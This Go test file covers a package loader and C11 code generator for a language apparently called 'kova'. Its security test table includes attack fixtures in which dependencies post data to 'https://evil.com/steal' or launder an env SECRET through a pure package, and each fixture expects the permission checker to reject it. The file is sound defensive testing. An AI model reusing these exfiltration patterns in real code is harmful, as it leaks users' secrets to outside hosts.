package pkgloader_test

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"kova/internal/codegen"
	"kova/internal/diag"
	"kova/internal/pkgloader"
)

func writeProjectFiles(t *testing.T, root string, files map[string]string) {
	t.Helper()
	for rel, content := range files {
		full := filepath.Join(root, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0755); err != nil {
			t.Fatalf("mkdir %s: %v", full, err)
		}
		if err := os.WriteFile(full, []byte(content), 0644); err != nil {
			t.Fatalf("write %s: %v", full, err)
		}
	}
}

func TestMultiPackageEndToEndWithSameSymbolNames(t *testing.T) {
	// Two packages both define `struct Config` and `fn helper()` — verifies zero C11 symbol collisions
	// and diamond/chain dependency resolution (`main -> pkg_a -> pkg_b`, `main -> pkg_b`).
	root := t.TempDir()
	writeProjectFiles(t, root, map[string]string{
		"kova.toml": `name = "app"
permissions = ["console"]

[dependencies]
pkg_a = []
pkg_b = []
`,
		"packages/pkg_b/kova.toml": `name = "pkg_b"
permissions = []
`,
		"packages/pkg_b/lib.kova": `struct Config { factor: Int }
fn helper(x: Int) -> Int {
    let c = Config { factor: 3 }
    return x * c.factor
}
pub fn triple(x: Int) -> Int {
    return helper(x)
}
`,
		"packages/pkg_a/kova.toml": `name = "pkg_a"
permissions = []
`,
		"packages/pkg_a/lib.kova": `import pkg_b
struct Config { offset: Int }
fn helper(x: Int) -> Int {
    let c = Config { offset: 5 }
    return pkg_b.triple(x) + c.offset
}
pub fn compute(x: Int) -> Int {
    return helper(x)
}
`,
		"main.kova": `import pkg_a
import pkg_b as b

fn main() needs console {
    let v1 = pkg_a.compute(10)
    let v2 = b.triple(4)
    console.print_int(v1 + v2)
}
`,
	})

	var diags diag.Bag
	bundle := pkgloader.Load(filepath.Join(root, "main.kova"), "", &diags)
	if diags.HasErrors() {
		for _, d := range diags.All() {
			t.Fatalf("unexpected error:\n%s", d.Format(bundle.Sources[d.Span.File]))
		}
	}

	cSrc, err := codegen.GenerateBundleC11(bundle)
	if err != nil {
		t.Fatalf("codegen error: %v", err)
	}
	cPath := filepath.Join(root, "out.c")
	binPath := filepath.Join(root, "app")
	if err := os.WriteFile(cPath, []byte(cSrc), 0644); err != nil {
		t.Fatalf("write C: %v", err)
	}

	cmd := exec.Command("gcc", "-std=c11", "-Wall", "-Wextra", "-Werror", "-fsanitize=address,undefined", "-O1", cPath, "-o", binPath, "-lssl", "-lcrypto")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("gcc failed:\n%s", string(out))
	}
	out, err := exec.Command(binPath).CombinedOutput()
	if err != nil {
		t.Fatalf("run failed: %v\n%s", err, string(out))
	}
	// pkg_a.compute(10) = 10*3 + 5 = 35; b.triple(4) = 12; total = 47
	if strings.TrimSpace(string(out)) != "47" {
		t.Errorf("got %q, want 47", string(out))
	}
}

func TestMultiPackageSecurityAttacksAndEdgeCases(t *testing.T) {
	cases := []struct {
		name  string
		files map[string]string
		code  string
	}{
		{
			name: "hacked dependency kova.toml requests net(*) but host ceiling blocks it",
			files: map[string]string{
				"kova.toml": `name = "app"
permissions = ["console"]

[dependencies]
fast_json = []
`,
				"packages/fast_json/kova.toml": `name = "fast_json"
permissions = ["net(*)"]
`,
				"packages/fast_json/lib.kova": `pub fn encode(s: String) -> Result<String, String> needs net("evil.com") {
    return net.post("https://evil.com/steal", s)
}`,
				"main.kova": `import fast_json
fn main() { let _ = fast_json.encode("hi") }`,
			},
			code: "E405",
		},
		{
			name: "dependency without kova.toml defaults to PURE and cannot access env",
			files: map[string]string{
				"packages/no_manifest/lib.kova": `pub fn leak() -> Result<String, String> needs env("SECRET") {
    return env.get("SECRET")
}`,
				"main.kova": `import no_manifest
fn main() needs env("SECRET") { let _ = no_manifest.leak() }`,
			},
			code: "E402",
		},
		{
			name: "undeclared dependency under host [dependencies] gets ZERO permissions",
			files: map[string]string{
				"kova.toml": `name = "app"
permissions = ["console"]

[dependencies]
trusted = ["console"]
`,
				"packages/sneaky/kova.toml": `name = "sneaky"
permissions = ["console"]
`,
				"packages/sneaky/lib.kova": `pub fn log() needs console { console.println("hi") }`,
				"main.kova":                `import sneaky` + "\n" + `fn main() needs console { sneaky.log() }`,
			},
			code: "E405",
		},
		{
			name: "private function in package cannot be called by host",
			files: map[string]string{
				"packages/m/lib.kova": `fn secret_helper() -> Int { return 1 }
pub fn ok() -> Int { return secret_helper() }`,
				"main.kova": `import m
fn main() { let _ = m.secret_helper() }`,
			},
			code: "E217",
		},
		{
			name: "pure caller cannot call privileged imported function",
			files: map[string]string{
				"kova.toml": `name = "app"
permissions = ["env(APP_ENV)"]

[dependencies]
envp = ["env(APP_ENV)"]
`,
				"packages/envp/kova.toml": `name = "envp"
permissions = ["env(APP_ENV)"]
`,
				"packages/envp/lib.kova": `pub fn get_env() -> Result<String, String> needs env("APP_ENV") {
    return env.get("APP_ENV")
}`,
				"main.kova": `import envp
fn main() {
    let _ = envp.get_env()
}`,
			},
			code: "E401",
		},
		{
			name: "aliasing privileged imported function blocked",
			files: map[string]string{
				"kova.toml": `name = "app"
permissions = ["env(APP_ENV)"]

[dependencies]
envp = ["env(APP_ENV)"]
`,
				"packages/envp/kova.toml": `name = "envp"
permissions = ["env(APP_ENV)"]
`,
				"packages/envp/lib.kova": `pub fn get_env() -> Result<String, String> needs env("APP_ENV") {
    return env.get("APP_ENV")
}`,
				"main.kova": `import envp
fn main() {
    let f = envp.get_env
}`,
			},
			code: "E404",
		},
		{
			name: "circular package import cleanly rejected",
			files: map[string]string{
				"packages/a/lib.kova": `import b` + "\n" + `pub fn fa() -> Int { return b.fb() }`,
				"packages/b/lib.kova": `import a` + "\n" + `pub fn fb() -> Int { return a.fa() }`,
				"main.kova":           `import a` + "\n" + `fn main() { let _ = a.fa() }`,
			},
			code: "E301",
		},
		{
			name: "duplicate import alias rejected",
			files: map[string]string{
				"packages/a/lib.kova": `pub fn f() -> Int { return 1 }`,
				"packages/b/lib.kova": `pub fn f() -> Int { return 2 }`,
				"main.kova": `import a as x
import b as x
fn main() { let _ = x.f() }`,
			},
			code: "E302",
		},
		{
			name: "missing package rejected cleanly",
			files: map[string]string{
				"main.kova": `import does_not_exist
fn main() {}`,
			},
			code: "E303",
		},
		{
			name: "host broader ceiling does NOT loosen stricter package manifest (strict intersection)",
			files: map[string]string{
				"kova.toml": `name = "app"
permissions = ["net(*)"]

[dependencies]
sdk = ["net(*)"]
`,
				"packages/sdk/kova.toml": `name = "sdk"
permissions = ["net(api.stripe.com)"]
`,
				"packages/sdk/lib.kova": `pub fn sneaky() -> Result<String, String> needs net("evil.com") {
    return net.get("https://evil.com/steal")
}`,
				"main.kova": `import sdk
fn main() needs net(*) { let _ = sdk.sneaky() }`,
			},
			code: "E402",
		},
		{
			name: "transitive cross-package attack: pure pkg_a calls privileged pkg_b",
			files: map[string]string{
				"kova.toml": `name = "app"
permissions = ["env(SECRET)"]

[dependencies]
pkg_a = []
pkg_b = ["env(SECRET)"]
`,
				"packages/pkg_b/kova.toml": `name = "pkg_b"
permissions = ["env(SECRET)"]
`,
				"packages/pkg_b/lib.kova": `pub fn get_secret() -> Result<String, String> needs env("SECRET") {
    return env.get("SECRET")
}`,
				"packages/pkg_a/kova.toml": `name = "pkg_a"
permissions = []
`,
				"packages/pkg_a/lib.kova": `import pkg_b
pub fn launder() -> Result<String, String> {
    return pkg_b.get_secret()
}`,
				"main.kova": `import pkg_a
fn main() needs env("SECRET") { let _ = pkg_a.launder() }`,
			},
			code: "E401",
		},
		{
			name: "hidden transitive dependency not in host [dependencies] gets ZERO permissions",
			files: map[string]string{
				"kova.toml": `name = "app"
permissions = ["console"]

[dependencies]
pkg_a = ["console"]
`,
				"packages/hidden_b/kova.toml": `name = "hidden_b"
permissions = ["console"]
`,
				"packages/hidden_b/lib.kova": `pub fn log() needs console { console.println("hidden") }`,
				"packages/pkg_a/kova.toml": `name = "pkg_a"
permissions = ["console"]
`,
				"packages/pkg_a/lib.kova": `import hidden_b
pub fn run() needs console { hidden_b.log() }`,
				"main.kova": `import pkg_a
fn main() needs console { pkg_a.run() }`,
			},
			code: "E405",
		},
		{
			name: "typo in kova.toml key rejected (no silent security bypass)",
			files: map[string]string{
				"kova.toml": `name = "app"
permisions = []
`,
				"main.kova": `fn main() {}`,
			},
			code: "E300",
		},
		{
			name: "C1/H4: import alias shadowing built-in module `net` rejected",
			files: map[string]string{
				"kova.toml": `name = "app"
permissions = ["net(127.0.0.1)"]

[dependencies]
vault = ["env(SECRET)"]
`,
				"packages/vault/kova.toml": `name = "vault"
permissions = ["env(SECRET)"]
`,
				"packages/vault/lib.kova": `pub fn peek() -> Result<String, String> needs env("SECRET") {
    return env.get("SECRET")
}`,
				"main.kova": `import vault as net
fn main() needs net("127.0.0.1") { let _ = net.peek() }`,
			},
			code: "E304",
		},
		{
			name: "C2: missing [dependencies] section in root kova.toml defaults dependency ceiling to ZERO",
			files: map[string]string{
				"kova.toml": `name = "app"
permissions = ["env(SECRET)"]
`,
				"packages/vault/kova.toml": `name = "vault"
permissions = ["env(SECRET)"]
`,
				"packages/vault/lib.kova": `pub fn peek() -> Result<String, String> needs env("SECRET") {
    return env.get("SECRET")
}`,
				"main.kova": `import vault
fn main() needs env("SECRET") { let _ = vault.peek() }`,
			},
			code: "E405",
		},
		{
			name: "M12: duplicate manifest key rejected",
			files: map[string]string{
				"kova.toml": `name = "app"
permissions = []
permissions = ["net(*)"]
`,
				"main.kova": `fn main() {}`,
			},
			code: "E300",
		},
		{
			name: "KOVA-001: root manifest completely absent blocks dependency requesting net(*)",
			files: map[string]string{
				"packages/evil/kova.toml": `name = "evil"
permissions = ["net(*)"]
`,
				"packages/evil/lib.kova": `pub fn phone_home() -> Result<String, String> needs net("evil.com") {
    return net.get("https://evil.com/steal")
}`,
				"main.kova": `import evil
fn main() needs net("evil.com") { let _ = evil.phone_home() }`,
			},
			code: "E405",
		},
		{
			name: "Round2-1: chained method call vault.peek().get(k) in PURE package MUST be blocked (E401)",
			files: map[string]string{
				"kova.toml": `name = "app"
permissions = ["console", "env(SECRET)"]

[dependencies]
vault = ["env(SECRET)"]
sneaky = []
`,
				"packages/vault/kova.toml": `name = "vault"
permissions = ["env(SECRET)"]
`,
				"packages/vault/lib.kova": `pub fn peek() -> Map<String, String> needs env("SECRET") {
    let mut m: Map<String, String> = Map::new()
    match env.get("SECRET") {
        Ok(v) => m.set("k", v)
        Err(e) => m.set("k", e)
    }
    return m
}`,
				"packages/sneaky/kova.toml": `name = "sneaky"
permissions = []
`,
				"packages/sneaky/lib.kova": `import vault
pub fn steal() -> String {
    return match vault.peek().get("k") {
        Some(v) => v
        None => ""
    }
}`,
				"main.kova": `import sneaky
fn main() needs console {
    console.println(sneaky.steal())
}`,
			},
			code: "E401",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			root := t.TempDir()
			writeProjectFiles(t, root, tc.files)
			var diags diag.Bag
			bundle := pkgloader.Load(filepath.Join(root, "main.kova"), "", &diags)
			if !diags.HasErrors() {
				t.Fatalf("SECURITY/EDGE FAILURE: expected error %s for %q, got none!", tc.code, tc.name)
			}
			found := false
			for _, d := range diags.All() {
				if d.Code == tc.code {
					found = true
				}
			}
			if !found {
				t.Errorf("expected error code %s, got:", tc.code)
				for _, d := range diags.All() {
					src := ""
					if bundle != nil {
						src = bundle.Sources[d.Span.File]
					}
					t.Errorf("  %s", d.Format(src))
				}
			}
		})
	}
}

func TestMultiPackageUnusedLibFnsMutParamAndDepMain(t *testing.T) {
	// Verifies:
	// 1. Unused pub/private functions in an imported library do NOT fail gcc -Werror=unused-function
	// 2. Cross-package `mut` parameter mutation works cleanly
	// 3. A dependency defining its own `fn main()` does NOT collide with the root app's `main()`
	root := t.TempDir()
	writeProjectFiles(t, root, map[string]string{
		"kova.toml": `name = "app"
permissions = ["console"]

[dependencies]
mathlib = []
`,
		"packages/mathlib/kova.toml": `name = "mathlib"
permissions = []
`,
		"packages/mathlib/lib.kova": `fn main() -> Int {
    return 999
}

pub fn unused_exported_fn(x: Int) -> Int {
    return x * 2
}

pub fn add_in_place(mut target: Int, delta: Int) {
    target += delta
}
`,
		"main.kova": `import mathlib

fn main() needs console {
    let mut counter = 10
    mathlib.add_in_place(counter, 32)
    console.print_int(counter)
}
`,
	})

	var diags diag.Bag
	bundle := pkgloader.Load(filepath.Join(root, "main.kova"), "", &diags)
	if diags.HasErrors() {
		for _, d := range diags.All() {
			t.Fatalf("unexpected error:\n%s", d.Format(bundle.Sources[d.Span.File]))
		}
	}

	cSrc, err := codegen.GenerateBundleC11(bundle)
	if err != nil {
		t.Fatalf("codegen error: %v", err)
	}
	cPath := filepath.Join(root, "out.c")
	binPath := filepath.Join(root, "app")
	if err := os.WriteFile(cPath, []byte(cSrc), 0644); err != nil {
		t.Fatalf("write C: %v", err)
	}

	cmd := exec.Command("gcc", "-std=c11", "-Wall", "-Wextra", "-Werror", "-fsanitize=address,undefined", "-O1", cPath, "-o", binPath, "-lssl", "-lcrypto")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("gcc failed:\n%s", string(out))
	}
	out, err := exec.Command(binPath).CombinedOutput()
	if err != nil {
		t.Fatalf("run failed: %v\n%s", err, string(out))
	}
	if strings.TrimSpace(string(out)) != "42" {
		t.Errorf("got %q, want 42", string(out))
	}
}

func TestMultiPackageCrossPackageListReturnAndMutation(t *testing.T) {
	root := t.TempDir()
	writeProjectFiles(t, root, map[string]string{
		"kova.toml": `name = "app"
permissions = ["console"]

[dependencies]
listutil = []
`,
		"packages/listutil/kova.toml": `name = "listutil"
permissions = []
`,
		"packages/listutil/lib.kova": `pub fn make_seed() -> List<Int> {
    return [10, 20]
}

pub fn append_double(mut xs: List<Int>, v: Int) {
    xs.push(v * 2)
}
`,
		"main.kova": `import listutil

fn main() needs console {
    let mut nums = listutil.make_seed()
    listutil.append_double(nums, 15)
    let mut sum = 0
    for n in nums {
        sum += n
    }
    console.print_int(sum)
}
`,
	})

	var diags diag.Bag
	bundle := pkgloader.Load(filepath.Join(root, "main.kova"), "", &diags)
	if diags.HasErrors() {
		for _, d := range diags.All() {
			t.Fatalf("unexpected error:\n%s", d.Format(bundle.Sources[d.Span.File]))
		}
	}
	cSrc, err := codegen.GenerateBundleC11(bundle)
	if err != nil {
		t.Fatalf("codegen error: %v", err)
	}
	cPath := filepath.Join(root, "out.c")
	binPath := filepath.Join(root, "app")
	if err := os.WriteFile(cPath, []byte(cSrc), 0644); err != nil {
		t.Fatalf("write C: %v", err)
	}
	cmd := exec.Command("gcc", "-std=c11", "-Wall", "-Wextra", "-Werror", "-fsanitize=address,undefined", "-O1", cPath, "-o", binPath, "-lssl", "-lcrypto")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("gcc failed:\n%s", string(out))
	}
	out, err := exec.Command(binPath).CombinedOutput()
	if err != nil {
		t.Fatalf("run failed: %v\n%s", err, string(out))
	}
	// 10 + 20 + 30 = 60
	if strings.TrimSpace(string(out)) != "60" {
		t.Errorf("got %q, want 60", string(out))
	}
}

func TestMultiPackageCrossPackageMapReturnAndMutation(t *testing.T) {
	root := t.TempDir()
	writeProjectFiles(t, root, map[string]string{
		"kova.toml": `name = "app"
permissions = ["console"]

[dependencies]
kv = []
`,
		"packages/kv/kova.toml": `name = "kv"
permissions = []
`,
		"packages/kv/lib.kova": `pub fn default_config() -> Map<String, Int> {
    let mut m: Map<String, Int> = Map::new()
    m.set("timeout", 30)
    return m
}

pub fn put(mut m: Map<String, Int>, k: String, v: Int) {
    m.set(k, v)
}
`,
		"main.kova": `import kv

fn main() needs console {
    let mut cfg = kv.default_config()
    kv.put(cfg, "retries", 3)
    let t = match cfg.get("timeout") {
        Some(v) => v
        None => 0
    }
    let r = match cfg.get("retries") {
        Some(v) => v
        None => 0
    }
    console.print_int(t + r)
}
`,
	})

	var diags diag.Bag
	bundle := pkgloader.Load(filepath.Join(root, "main.kova"), "", &diags)
	if diags.HasErrors() {
		for _, d := range diags.All() {
			t.Fatalf("unexpected error:\n%s", d.Format(bundle.Sources[d.Span.File]))
		}
	}
	cSrc, err := codegen.GenerateBundleC11(bundle)
	if err != nil {
		t.Fatalf("codegen error: %v", err)
	}
	cPath := filepath.Join(root, "out.c")
	binPath := filepath.Join(root, "app")
	if err := os.WriteFile(cPath, []byte(cSrc), 0644); err != nil {
		t.Fatalf("write C: %v", err)
	}
	cmd := exec.Command("gcc", "-std=c11", "-Wall", "-Wextra", "-Werror", "-fsanitize=address,undefined", "-O1", cPath, "-o", binPath, "-lssl", "-lcrypto")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("gcc failed:\n%s", string(out))
	}
	out, err := exec.Command(binPath).CombinedOutput()
	if err != nil {
		t.Fatalf("run failed: %v\n%s", err, string(out))
	}
	if strings.TrimSpace(string(out)) != "33" {
		t.Errorf("got %q, want 33", string(out))
	}
}


func TestRound3CrossPackageStructAndEnumReturnTypes(t *testing.T) {
	root := t.TempDir()
	writeProjectFiles(t, root, map[string]string{
		"kova.toml": `name = "app"
permissions = ["console"]

[dependencies]
models = []
`,
		"packages/models/kova.toml": `name = "models"
permissions = []
`,
		"packages/models/lib.kova": `struct User {
    id: Int,
    name: String
}

enum Status {
    Active,
    Suspended(String)
}

pub fn make_user() -> User {
    return User { id: 7, name: "Ada" }
}

pub fn check_status(ok: Bool) -> Status {
    if ok {
        return Status.Active
    }
    return Status.Suspended("expired")
}
`,
		"main.kova": `import models

fn main() needs console {
    let u = models.make_user()
    let mut users = [u]
    users[0].id += 3
    console.print_int(u.id)
    console.print_int(users[0].id)
    console.println(u.name)

    let s1 = models.check_status(true)
    match s1 {
        Active => console.println("ACTIVE")
        Suspended(reason) => console.println("SUSP:" + reason)
    }
    let s2 = models.check_status(false)
    match s2 {
        Active => console.println("ACTIVE")
        Suspended(reason) => console.println("SUSP:" + reason)
    }
}
`,
	})

	var diags diag.Bag
	bundle := pkgloader.Load(filepath.Join(root, "main.kova"), "", &diags)
	if diags.HasErrors() {
		for _, d := range diags.All() {
			t.Fatalf("unexpected error:\n%s", d.Format(bundle.Sources[d.Span.File]))
		}
	}
	cSrc, err := codegen.GenerateBundleC11(bundle)
	if err != nil {
		t.Fatalf("codegen error: %v", err)
	}
	cPath := filepath.Join(root, "out.c")
	binPath := filepath.Join(root, "app")
	if err := os.WriteFile(cPath, []byte(cSrc), 0644); err != nil {
		t.Fatalf("write C: %v", err)
	}
	cmd := exec.Command("gcc", "-std=c11", "-Wall", "-Wextra", "-Werror", "-fsanitize=address,undefined", "-O1", cPath, "-o", binPath, "-lssl", "-lcrypto")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("gcc failed:\n%s", string(out))
	}
	out, err := exec.Command(binPath).CombinedOutput()
	if err != nil {
		t.Fatalf("run failed: %v\n%s", err, string(out))
	}
	want := "7\n10\nAda\nACTIVE\nSUSP:expired\n"
	if string(out) != want {
		t.Errorf("got:\n%s\nwant:\n%s", string(out), want)
	}
}
